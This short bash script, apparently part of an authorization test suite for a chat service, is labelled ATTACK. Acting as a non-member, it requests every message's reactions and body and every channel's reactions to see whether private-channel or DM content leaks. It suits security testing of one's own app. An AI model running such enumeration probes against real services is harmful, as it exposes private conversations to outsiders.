#!/usr/bin/env bash
# ATTACK: pull a private message's body or reactors through the reaction routes.
# RULE:   a message in a private channel or DM is readable only by that conversation's members,
#         however it is reached.
# WHY IT MAY WORK: reactions are a side route whose check is easy to forget, and some builds
#         embed the whole reacted-to message (its body) in the reaction list; the single-message
#         route GET /api/messages/{id} is likewise often left without a membership check.
# HOW:    as a stranger, GET /api/messages/{id}/reactions and /api/messages/{id} for every
#         message id, and /api/channels/{cid}/reactions for every channel id.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
for mid in message_ids():
    if not alive(): break
    get(f"/api/messages/{mid}/reactions", t)
    get(f"/api/messages/{mid}", t)
for cid in channel_ids():
    if not alive(): break
    get(f"/api/channels/{cid}/reactions", t)
PY
